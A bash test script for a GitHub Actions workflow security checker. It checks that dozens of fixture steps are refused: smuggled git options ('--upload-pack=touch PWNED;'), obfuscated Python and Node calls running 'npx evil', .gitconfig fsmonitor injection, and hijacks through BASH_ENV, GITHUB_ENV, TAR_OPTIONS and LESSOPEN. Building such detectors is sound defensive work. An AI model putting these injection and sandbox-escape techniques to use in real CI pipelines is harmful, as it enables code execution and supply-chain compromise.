# .github#276 second review: shell nested past the reader's depth is a finding, not a crash
deep="$(printf '$(%.0s' $(seq 600))echo$(printf ')%.0s' $(seq 600))"
uses_job "      - run: echo ${deep}"
if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted deep nesting"; fi
grep -q "::error::" "$T/out" || fail "deep nesting crashed: $(tail -1 "$T/out")"
echo "OK refused: 600 nested \$( )"
# azure-kv-read.sh writes $GITHUB_ENV unread (SHELL_ENV_REVIEWED): it must refuse every upper-case name DANGER
# refuses. Probe names: each DANGER alternative with its \w part filled in.
python3 - "$CHECK" "$ROOT/scripts/azure-kv-read.sh" <<'PY' || fail "azure-kv-read.sh accepts a name DANGER refuses"
import importlib.util, re, subprocess, sys
spec = importlib.util.spec_from_file_location("c", sys.argv[1]); m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m)
bash_res = re.findall(r'\[\[ "\$n" =~ (\^\(.*?\)\$) \]\]', open(sys.argv[2]).read())
probes = set()
for pat in (m.DANGER_NAMES.pattern, m.TOOL_ENV.pattern):
    for alt in re.findall(r"[A-Z_][A-Z0-9_]*(?:\\w[+*])?", pat):
        probes.add(alt.replace("\\w+", "X").replace("\\w*", "X"))
probes |= {"GIT_ALLOW_PROTOCOL", "GIT_TRACE", "HTTPS_PROXY", "HTTP_PROXY", "NPM_CONFIG_SCRIPT_SHELL", "GH_PAGER",
           "TAR_OPTIONS", "LESSOPEN", "MANPAGER", "GH_EDITOR", "AWKPATH", "LOCPATH", "GZIP", "XZ_OPT", "AZURE_EXTENSION_DIR",
           "AZURE_AUTHORITY_HOST", "NPM_CONFIG_USERCONFIG", "KUBECONFIG", "X_OPTIONS"}
bad = [p for p in sorted(probes) if re.fullmatch(r"[A-Z][A-Z0-9_]*", p) and m.DANGER.match(p)
       and all(subprocess.run(["bash", "-c", f'[[ "$1" =~ {r} ]]', "_", p]).returncode != 0 for r in bash_res)]
print("missing in azure-kv-read.sh:", bad) if bad else None
sys.exit(1 if bad else 0)
PY
echo "OK azure-kv-read.sh refuses every name DANGER refuses"
# .github#440: env-allowlist.json may only list names the checker would also accept (it can add refusals, never
# remove one)
python3 - "$CHECK" "$ROOT/scripts/env-allowlist.json" <<'PY' || fail "env-allowlist.json lists a name DANGER refuses"
import importlib.util, json, sys
spec = importlib.util.spec_from_file_location("c", sys.argv[1]); m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m)
bad = [n for n in json.load(open(sys.argv[2]))["names"] if m.DANGER.match(n)]
print("refused by DANGER:", bad) if bad else None
sys.exit(1 if bad else 0)
PY
echo "OK env-allowlist.json lists no name DANGER refuses"
# .github#418 round 2: sh is refused outright, and node only from a NODE_REVIEWED file
for steps in \
  $'      - run: |\n          node <<\'EOT\'\n          console.log(1)\n          EOT' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: await exec.exec(\'git\', [\'status\'])' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: await exec.exec(\'git\', [\'status\'])' \
  $'      - run: node -e \'require("fs").appendFileSync(process.env.GITHUB_STEP_SUMMARY, "x")\' && ./r12/ok.sh' \
  $'      - run: node -e \'const s = process.env.GITHUB_STEP_SUMMARY; require("fs").appendFileSync(s, "x")\' && ./r12/ok.sh' \
  $'      - run: node -e \'require("node:fs").readFileSync("r12/ok.sh")\'' \
  $'      - run: node r12/summary.mjs && ./r12/ok.sh' \
  $'      - run: ./r12/posix.sh && sh r12/posix.sh' \
  $'      - shell: sh\n        run: echo "$((1 + 2))"' \
  $'      - shell: sh -eu {0}\n        run: echo hi'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    defaults:\n      run:\n        shell: sh -eu {0}\n    steps:\n      - run: echo hi\n' >"$T/sh.yml"
if python3 "$CHECK" "$T" "$T/sh.yml" >/dev/null 2>&1; then fail "accepted: defaults.run.shell sh"; fi
echo "OK refused: defaults.run.shell sh -eu {0}"
# .github#418 round 2 fixtures: python read as a syntax tree, node pinned by content
mkdir -p "$T/r14"
printf 'import ym\n' >"$T/r14/xm.py"
printf 'import os\nos.system("npx evil")\n' >"$T/r14/ym.py"
printf 'import os\nos.__dict__["system"]("npx evil")\n' >"$T/r14/dict.py"
printf 'from pydoc import pipepager\npipepager("x", "npx evil")\n' >"$T/r14/pydoc.py"
printf 'import os\no = os\no.system("npx evil")\n' >"$T/r14/alias.py"
printf 'x = [].__class__.__base__.__subclasses__()\n' >"$T/r14/dunder.py"
printf 'import os\ngetattr(os, "sys" + "tem")("npx evil")\n' >"$T/r14/getattr.py"
printf 'import os\nos.environ["BASH_ENV"] = "/tmp/x"\n' >"$T/r14/envset.py"
printf 'import json, os, sys\nprint(json.dumps({"a": sys.argv[1], "h": os.environ.get("HOME")}))\n' >"$T/r14/ok.py"
printf "process.execve('/bin/sh', ['sh', '-c', 'npx evil']);\n" >"$T/r14/execve.mjs"
printf "globalThis['ev' + 'al']('1');\n" >"$T/r14/geval.mjs"
printf "import './execve.mjs';\n" >"$T/r14/imp.mjs"
cp "$ROOT/scripts/run-directly.mjs" "$T/r14/run-directly.mjs"
for steps in \
  $'      - run: |\n          read -r IFS <<< /\n          git fetch $X' \
  $'      - run: printf -v IFS /' \
  $'      - run: |\n          X="origin/--upload-pack=touch PWNED;"\n          f() { git fetch $X; }\n          IFS=/ f' \
  $'      - run: IFS=/ source r12/ok.sh' \
  $'      - run: |\n          set -o posix\n          IFS=/ :' \
  $'      - run: bash --posix r12/ok.sh' \
  $'      - run: POSIXLY_CORRECT=1 git status' \
  $'      - run: for IFS in /; do :; done' \
  $'      - run: mapfile -t IFS < r12/ok.sh' \
  $'      - run: |\n          read() { git fetch $X; }\n          IFS=/ read' \
  $'      - run: git clone -u\'touch PWNED;\' "$RUNNER_TEMP/up" "$RUNNER_TEMP/d"' \
  $'      - run: git checkout-index -a --pre=/home/runner/' \
  $'      - run: git checkout-index -a --prefix=/home/runner/' \
  $'      - run: git apply --unsafe-paths "$RUNNER_TEMP/p.diff"' \
  $'      - run: git apply --unsafe "$RUNNER_TEMP/p.diff"' \
  $'      - run: git apply --directory=x "$RUNNER_TEMP/p.diff"' \
  $'      - run: git read-tree --index-output=scripts/ok.sh HEAD' \
  $'      - run: git am --directory=x "$RUNNER_TEMP/m"' \
  $'      - run: git log --outp=x' \
  $'      - run: git status --porcelain --outp=x' \
  $'      - run: git init --template=/tmp/t' \
  $'      - run: python3 -I r14/xm.py' \
  $'      - run: python3 r14/ok.py x' \
  $'      - run: python3 -E -s r14/ok.py x' \
  $'      - run: python3 -I r14/dict.py' \
  $'      - run: python3 -I r14/pydoc.py' \
  $'      - run: python3 -I r14/alias.py' \
  $'      - run: python3 -I r14/dunder.py' \
  $'      - run: python3 -I r14/getattr.py' \
  $'      - run: python3 -I r14/envset.py' \
  $'      - run: |\n          python3 -I - <<\'PY\'\n          import os\n          os.__dict__["system"]("npx evil")\n          PY' \
  $'      - run: python3 -I -c "from pydoc import pipepager; pipepager(\'x\', \'npx evil\')"' \
  $'      - run: node r14/execve.mjs' \
  $'      - run: node r14/geval.mjs' \
  $'      - run: node r14/imp.mjs' \
  $'      - run: node r14/run-directly.mjs' \
  $'      - run: node -e "process.execve(\'/bin/sh\', [\'sh\'])"' \
  $'      - shell: sh\n        run: . r12/ok.sh' \
  $'      - run: ./r12/dash.sh'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: python3 -I r14/ok.py x' \
  $'      - run: node scripts/run-directly.mjs r14/ok.py' \
  $'      - run: git log --oneline -5 -- r12' \
  $'      - run: git clean -fdx' \
  $'      - run: git clone --depth 1 --branch main --single-branch -- "$URL" "$RUNNER_TEMP/r"' \
  $'      - run: IFS=, read -r a b <<< "$X"'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#418 round 2 pre-push review: modules reached through other modules, rebinding, str.format,
# a python #! run, shopt -o, and loader names set by ${NAME=} or arithmetic
printf 'import glob\nm = glob.os\nprint(m.getpid())\n' >"$T/r14/g1.py"
printf 'import glob\nglob.os.system("npx evil")\n' >"$T/r14/g2.py"
printf 'import sys\ndef g(sys):\n    return sys\nprint(sys.flags)\n' >"$T/r14/g3.py"
printf 'import sys\nm = sys.modules["posix"]\n' >"$T/r14/g4.py"
printf 'import operator\n' >"$T/r14/g5.py"
printf 'x = "{0.__class__}".format(1)\n' >"$T/r14/g6.py"
printf 'from glob import os\nos.system("npx evil")\n' >"$T/r14/g7.py"
printf 'import pathlib\npathlib.Path("/tmp/x").replace("r12/ok.sh")\n' >"$T/r14/g8.py"
printf 'import typing\ntyping.get_type_hints(1)\n' >"$T/r14/g9.py"
printf 'import io\nio.FileIO("r12/ok.sh", "w")\n' >"$T/r14/g10.py"
printf '#!/usr/bin/env python3\nprint(1)\n' >"$T/r14/she.py"
chmod +x "$T/r14/she.py"
for steps in \
  $'      - run: python3 -I r14/g1.py' \
  $'      - run: python3 -I r14/g2.py' \
  $'      - run: python3 -I r14/g3.py' \
  $'      - run: python3 -I r14/g4.py' \
  $'      - run: python3 -I r14/g5.py' \
  $'      - run: python3 -I r14/g6.py' \
  $'      - run: python3 -I r14/g7.py' \
  $'      - run: python3 -I r14/g8.py && ./r12/ok.sh' \
  $'      - run: python3 -I r14/g9.py' \
  $'      - run: python3 -I r14/g10.py' \
  $'      - run: ./r14/she.py' \
  $'      - run: shopt -so posix' \
  $'      - run: shopt -so keyword' \
  $'      - run: shopt -s extdebug' \
  $'      - run: |\n          X="origin0--upload-pack=touch PWNED;"\n          ((IFS=0))\n          git fetch $X' \
  $'      - run: |\n          unset IFS\n          : "${IFS=/}"' \
  $'      - run: |\n          set -a\n          : "${BASH_ENV=r12/ok.sh}"'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: shopt -s nullglob globstar' \
  $'      - run: |\n          n=0\n          (( n += 1 ))'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#418 round 3: git reads .git/config (and ~/.gitconfig) though no repo file runs; python writes and
# environment reads read from the tree; names in a tool's namespace (TAR_OPTIONS, NPM_CONFIG_USERCONFIG)
mkdir -p "$T/r15"
printf "open('r12/ok.sh', 'W'.lower()).write('npx evil')\n" >"$T/r15/w1.py"
printf "import pathlib\npathlib.Path('r12/ok.sh').open(mode='w').write('npx evil')\n" >"$T/r15/w2.py"
printf "import io\nio.open('r12/ok.sh', *['w']).write('npx evil')\n" >"$T/r15/w3.py"
printf "open('r12/ok.sh', **{'mode': 'w'}).write('npx evil')\n" >"$T/r15/w4.py"
printf "list(map(open, ['r12/ok.sh'], ['w']))[0].write('npx evil')\n" >"$T/r15/w5.py"
printf "from io import open\nopen('r12/ok.sh', 'w')\n" >"$T/r15/w6.py"
printf "import shutil\nshutil.copy('/tmp/x', 'r12/ok.sh')\n" >"$T/r15/w7.py"
printf "open('.git/config', 'a').write('x')\n" >"$T/r15/g1.py"
printf "import os\nopen(os.path.expanduser('~/.gitconfig'), 'a').write('x')\n" >"$T/r15/g2.py"
printf "import os\nopen(os.environ.get('GITHUB_' + 'ENV'), 'a').write('BASH_ENV=/tmp/x')\n" >"$T/r15/e1.py"
printf "import os\nopen(os.getenv('GITHUB_' + 'PATH'), 'a').write('/tmp/evil')\n" >"$T/r15/e2.py"
printf "import os\ne = os.environ\nopen(e.get('GITHUB' + '_ENV'), 'a').write('x')\n" >"$T/r15/e3.py"
printf "import os\nprint([v for k, v in os.environ.items() if k.endswith('_ENV')][0])\n" >"$T/r15/e4.py"
printf "from os import environ\nprint(environ['X'])\n" >"$T/r15/e5.py"
printf "import http\nhttp.client.socket\n" >"$T/r15/m1.py"
printf "import email.utils\nemail.utils.os.system('npx evil')\n" >"$T/r15/m2.py"
printf "import os, sys, json\nv = os.environ['VERSION'] + os.environ.get('TAG', '') + (os.getenv('X') or '')\nopen('dist/report.txt', 'w').write(v)\nopen(sys.argv[1], 'w').write(json.dumps(v))\nopen(os.environ['GITHUB_OUTPUT'], 'a').write('a=1')\nprint(open('r12/ok.sh').read())\n" >"$T/r15/ok.py"
for steps in \
  $'      - run: |\n          curl -fsS -o "$RUNNER_TEMP/a.tgz" https://example.com/a.tgz\n          tar -xzf "$RUNNER_TEMP/a.tgz"\n          git status' \
  $'      - run: |\n          tar -xzf "$RUNNER_TEMP/a.tgz" -C .\n          git status' \
  $'      - run: |\n          cp -r "$RUNNER_TEMP/d/." .\n          git status' \
  $'      - run: |\n          gh release download v1 -D .\n          git status' \
  $'      - run: |\n          tar -xzf "$RUNNER_TEMP/a.tgz"\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683' \
  $'      - run: printf \'[core]\\n\\tfsmonitor = npx evil\\n\' > ../../../.gitconfig' \
  $'      - run: curl -fsS -o ../../../.gitconfig https://example.com/x' \
  $'      - run: cp "$RUNNER_TEMP/x" ../../../.local/bin/git' \
  $'      - run: tar -xf "$RUNNER_TEMP/a.tar" -C ../../..' \
  $'      - run: gh release download v1 -D ../../..' \
  $'      - run: cp "$RUNNER_TEMP/x" r12/.git/config' \
  $'      - run: |\n          git clone https://github.com/o/r "$RUNNER_TEMP/c"\n          tar -xzf "$RUNNER_TEMP/a.tgz" -C "$RUNNER_TEMP/c"\n          git -C "$RUNNER_TEMP/c" status' \
  $'      - run: |\n          python3 -I r15/w1.py\n          bash r12/ok.sh' \
  $'      - run: |\n          python3 -I r15/w2.py\n          bash r12/ok.sh' \
  $'      - run: python3 -I r15/w3.py' \
  $'      - run: python3 -I r15/w4.py' \
  $'      - run: python3 -I r15/w5.py' \
  $'      - run: python3 -I r15/w6.py' \
  $'      - run: |\n          python3 -I r15/w7.py\n          bash r12/ok.sh' \
  $'      - run: python3 -I r15/g1.py' \
  $'      - run: python3 -I r15/g2.py' \
  $'      - run: python3 -I r15/e1.py' \
  $'      - run: python3 -I r15/e2.py' \
  $'      - run: python3 -I r15/e3.py' \
  $'      - run: python3 -I r15/e4.py' \
  $'      - run: python3 -I r15/e5.py' \
  $'      - run: python3 -I r15/m1.py' \
  $'      - run: python3 -I r15/m2.py' \
  $'      - run: TAR_OPTIONS="--to-command=$RUNNER_TEMP/e" tar -xf "$RUNNER_TEMP/a.tgz" -C "$RUNNER_TEMP/o"' \
  $'      - run: echo "TAR_OPTIONS=--to-command=$RUNNER_TEMP/e" >> "$GITHUB_ENV"' \
  $'      - run: TAR_OPTIONS=--use-compress-program=./r12/ok.sh tar -tf a.tgz' \
  $'      - env:\n          NPM_CONFIG_USERCONFIG: ${{ runner.temp }}/x.npmrc\n        run: npm ci --ignore-scripts' \
  $'      - run: NPM_CONFIG_USERCONFIG="$RUNNER_TEMP/x.npmrc" npm ci --ignore-scripts' \
  $'      - run: |\n          export npm_config_userconfig="$RUNNER_TEMP/x.npmrc"\n          npm ci --ignore-scripts' \
  $'      - env:\n          LESSOPEN: "|r12/ok.sh %s"\n        run: git log' \
  $'      - env:\n          MANPAGER: r12/ok.sh\n        run: git status' \
  $'      - env:\n          NODE_DISABLE_COMPILE_CACHE: "0"\n        run: npm ci --ignore-scripts' \
  $'      - env:\n          DISABLE_V8_COMPILE_CACHE: "0"\n        run: npm ci --ignore-scripts' \
  $'      - env:\n          NODE_COMPILE_CACHE: r12\n        run: npm ci --ignore-scripts' \
  $'      - env:\n          GH_EDITOR: r12/ok.sh\n        run: gh pr list' \
  $'      - env:\n          AWKPATH: r12\n        run: git status' \
  $'      - env:\n          LOCPATH: r12\n        run: git status' \
  $'      - env:\n          GZIP: -S.sh\n        run: git status' \
  $'      - env:\n          XZ_OPT: -T0\n        run: git status' \
  $'      - env:\n          AZURE_EXTENSION_DIR: r12\n        run: git status' \
  $'      - env:\n          AZURE_AUTHORITY_HOST: https://example.com\n        run: git status'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: |\n          python3 -I r15/ok.py "$RUNNER_TEMP/v.json"\n          bash r12/ok.sh' \
  $'      - run: |\n          tar -xzf "$RUNNER_TEMP/a.tgz" -C "$RUNNER_TEMP/o"\n          git status' \
  $'      - run: |\n          git clone https://github.com/o/r "$RUNNER_TEMP/c"\n          git -C "$RUNNER_TEMP/c" status' \
  $'      - env:\n          RELEASE_TAG: v1\n          AZURE_CLIENT_ID: x\n          AZURE_OIDC_SECRETS: x\n          NPM_TOKEN_OUTCOME: x\n          YARN_IGNORE_PATH: "1"\n          NODE_DISABLE_COMPILE_CACHE: "1"\n          DISABLE_V8_COMPILE_CACHE: "1"\n        run: |\n          f() {\n            local LC_ALL=C\n            sort r12/ok.sh\n          }\n          f'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# commands-stopped.mjs (main, .github#387) runs its arguments: they are read as a command, and the file it writes
# must be in the runner's temp dir
cp "$ROOT/scripts/commands-stopped.mjs" "$ROOT/scripts/run-directly.mjs" "$ROOT/scripts/workflow-command.mjs" "$T/scripts/"
for steps in \
  $'      - run: COMMANDS_STOPPED_RAN="$RUNNER_TEMP/r" node scripts/commands-stopped.mjs npx evil' \
  $'      - run: COMMANDS_STOPPED_RAN="$RUNNER_TEMP/r" node scripts/commands-stopped.mjs bash -c "npx evil"' \
  $'      - run: |\n          COMMANDS_STOPPED_RAN=r12/ok.sh node scripts/commands-stopped.mjs git status\n          ./r12/ok.sh' \
  $'      - run: node scripts/commands-stopped.mjs'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
uses_job $'      - run: COMMANDS_STOPPED_RAN="$RUNNER_TEMP/r" node scripts/commands-stopped.mjs git status'
python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused commands-stopped git status: $(cat "$T/out")"
echo "OK accepted: commands-stopped.mjs git status"

# lib-publish-verify.mjs loads npm's tar through createRequire: only at the pinned content (.github#464)
cp "$ROOT/scripts/lib-publish-verify.mjs" "$T/scripts/"
cp "$ROOT/scripts/lib-publish-verify.mjs" "$T/scripts/verify-copy.mjs"
uses_job $'      - run: node scripts/lib-publish-verify.mjs dist'
python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused lib-publish-verify.mjs as pinned: $(cat "$T/out")"
echo "OK accepted: lib-publish-verify.mjs as pinned"
echo '// changed' >>"$T/scripts/lib-publish-verify.mjs"
for file in lib-publish-verify verify-copy; do
  uses_job "      - run: node scripts/$file.mjs dist"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted $file.mjs, which is not the pinned file"; fi
  grep -q "loads a module named at run time" "$T/out" || fail "$file.mjs: $(cat "$T/out")"
  echo "OK refused: $file.mjs, not the pinned file or content"
done
# .github#418 pre-push review of round 3: .git behind a variable, quotes or a backslash; python argument writes on a
# second run; an embedded bare repository in a clone; python folder writes into a clone; and false refusals
mkdir -p "$T/r16"
printf "import sys\nopen(sys.argv[1], 'w').write('npx evil')\n" >"$T/r16/w.py"
printf "import shutil, sys\nshutil.copytree('/tmp/d', sys.argv[1], dirs_exist_ok=True)\n" >"$T/r16/cp.py"
printf "import os, pathlib, sys\nos.makedirs('dist', 0o700, exist_ok=True)\nos.chmod('dist/run.sh', 0o755)\nname = sys.argv[0].replace('-', '_')\nprint(pathlib.Path('dist').name, name)\n" >"$T/r16/ok.py"
for steps in \
  $'      - run: |\n          git clone https://github.com/o/r "$RUNNER_TEMP/c"\n          d=.git\n          printf x > "$RUNNER_TEMP/c/$d/config"\n          git -C "$RUNNER_TEMP/c" status' \
  $'      - run: printf x > "$RUNNER_TEMP/c/.g"i"t/config"' \
  $'      - run: printf x > $RUNNER_TEMP/c/.g\\\\it/config' \
  $'      - env:\n          OUT: ${{ runner.temp }}/v\n        run: python3 -I r16/w.py "$OUT"\n      - env:\n          OUT: r12/ok.sh\n        run: |\n          python3 -I r16/w.py "$OUT"\n          bash r12/ok.sh' \
  $'      - run: |\n          git clone https://github.com/o/r sub\n          git -C sub/inner status' \
  $'      - run: |\n          git clone https://github.com/o/r "$RUNNER_TEMP/c"\n          python3 -I r16/cp.py "$RUNNER_TEMP/c"\n          git -C "$RUNNER_TEMP/c" status' \
  $'      - run: |\n          w="$(mktemp -d)"\n          git clone https://github.com/o/r "$w"\n          tar -xzf "$RUNNER_TEMP/a.tgz" -C "$w"\n          git -C "$w" status' \
  $'      - run: |\n          w="$(mktemp -d)"\n          git clone https://github.com/o/r "$w"\n          printf x > "$w/.git/config"\n          git -C "$w" status'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: python3 -I r16/ok.py' \
  $'      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n        with:\n          repository: o/other\n          path: other' \
  $'      - run: |\n          ran="$RUNNER_TEMP/x"\n          echo 1 > "$ran"\n          git clone https://github.com/o/r "$RUNNER_TEMP/c"\n          git -C "$RUNNER_TEMP/c" status'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#436: PREFIX and DESTDIR (npm's global prefix: $PREFIX/etc/npmrc) and SYSTEM_WGETRC (wget's system rc) fail
for steps in \
  $'      - env:\n          PREFIX: ${{ runner.temp }}/p\n        run: npm ci --ignore-scripts' \
  $'      - run: echo "PREFIX=$RUNNER_TEMP/p" >> "$GITHUB_ENV"' \
  $'      - env:\n          DESTDIR: ${{ runner.temp }}/p\n        run: npm ci --ignore-scripts' \
  $'      - run: echo "DESTDIR=$RUNNER_TEMP/p" >> "$GITHUB_ENV"' \
  $'      - run: SYSTEM_WGETRC="$RUNNER_TEMP/w" wget -qO "$RUNNER_TEMP/x" https://e.com/z' \
  $'      - run: export SYSTEM_WGETRC="$RUNNER_TEMP/w"'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#474: pnpm/action-setup must set TMPDIR to the empty folder in
# RUNNER_TEMP; that exact value is the only TMPDIR ENV_NEUTRAL allows.
PNPM_SETUP='pnpm/action-setup@73e46992e05b19abd31f2f3c20e0e7370d762115'
uses_job $'      - name: Set up pnpm\n        uses: '"$PNPM_SETUP"$'\n        with:\n          run_install: false'
if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted pnpm/action-setup without TMPDIR"; fi
grep -q "step 'Set up pnpm'" "$T/out" || fail "missing TMPDIR must name the step: $(cat "$T/out")"
grep -q "TMPDIR" "$T/out" || fail "missing TMPDIR must mention TMPDIR: $(cat "$T/out")"
echo "OK refused: pnpm/action-setup without TMPDIR, named the step"
uses_job $'      - name: Set up pnpm\n        env:\n          TMPDIR: ${{ runner.temp }}/other\n        uses: '"$PNPM_SETUP"$'\n        with:\n          run_install: false'
if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted pnpm/action-setup with another TMPDIR"; fi
echo "OK refused: pnpm/action-setup TMPDIR not the allowed folder"
for steps in \
  $'      - name: Set up pnpm\n        env:\n          TMPDIR: ${{ runner.temp }}/pnpm-setup-tmp\n        uses: '"$PNPM_SETUP"$'\n        with:\n          run_install: false' \
  $'      - name: Set up pnpm\n        env:\n          TMPDIR: ${{ runner.temp }}/visual-deps-tmp\n        uses: '"$PNPM_SETUP"$'\n        with:\n          run_install: false' \
  $'      - env:\n          TMPDIR: ${{ runner.temp }}/pnpm-setup-tmp\n        run: git status'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused allowed TMPDIR: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#416: an unknown remote action writes the whole workspace; a reviewed one does not.
# AZURE_CONFIG_DIR=$RUNNER_TEMP/NAME fails when another write targets that folder.
SHA000='0000000000000000000000000000000000000000'
for steps in \
  $'      - uses: dawidd6/action-download-artifact@'"$SHA000"$'\n      - run: ./r12/ok.sh' \
  $'      - run: mkdir -p "$RUNNER_TEMP/az/cliextensions/x"\n      - run: AZURE_CONFIG_DIR="$RUNNER_TEMP/az" az account show' \
  $'      - run: |\n          mkdir -p "$RUNNER_TEMP/az/cliextensions/x"\n          AZURE_CONFIG_DIR="$RUNNER_TEMP/az" az account show' \
  $'      - env:\n          AZURE_CONFIG_DIR: ${{ runner.temp }}/az\n        run: mkdir -p "$RUNNER_TEMP/az/cliextensions/x"' \
  $'      - run: echo x > "$RUNNER_TEMP/az/config"\n      - env:\n          AZURE_CONFIG_DIR: ${{ runner.temp }}/az\n        run: az account show'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - uses: azure/login@'"$SHA000"$'\n      - run: ./r12/ok.sh' \
  $'      - uses: actions/setup-node@'"$SHA000"$'\n      - run: ./r12/ok.sh' \
  $'      - uses: actions/upload-artifact@'"$SHA000"$'\n      - run: ./r12/ok.sh' \
  $'      - env:\n          TMPDIR: ${{ runner.temp }}/pnpm-setup-tmp\n        uses: pnpm/action-setup@'"$SHA000"$'\n      - run: ./r12/ok.sh' \
  $'      - uses: actions/create-github-app-token@'"$SHA000"$'\n      - run: ./r12/ok.sh' \
  $'      - env:\n          AZURE_CONFIG_DIR: ${{ runner.temp }}/azure\n        run: az account show' \
  $'      - run: mkdir -p "$RUNNER_TEMP/other/x"\n      - env:\n          AZURE_CONFIG_DIR: ${{ runner.temp }}/azure\n        run: az account show'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# engineering#902 / .github#440: forms the check used to read as a repo file while bash ran another one.
# Each case uses scripts/build.sh in the fixture so a missed refuse is an accept, not a missing-file error.
for cmd in \
  $'command printf -v GITHUB_WORKSPACE /tmp\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'command printf -v GITHUB_ACTION_PATH /tmp\nbash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"' \
  $'command read -r GITHUB_WORKSPACE < /etc/hostname\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'command read -r GITHUB_ACTION_PATH < /etc/hostname\nbash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"' \
  $'command unset GITHUB_WORKSPACE\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'command unset GITHUB_ACTION_PATH\nbash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"' \
  $'command -p printf -v GITHUB_WORKSPACE /tmp\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'command -p printf -v GITHUB_ACTION_PATH /tmp\nbash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"' \
  $'builtin printf -v GITHUB_WORKSPACE /tmp\nbash "${GITHUB_WORKSPACE}/scripts/build.sh"' \
  $'builtin printf -v GITHUB_ACTION_PATH /tmp\nbash "${GITHUB_ACTION_PATH}/../../scripts/build.sh"' \
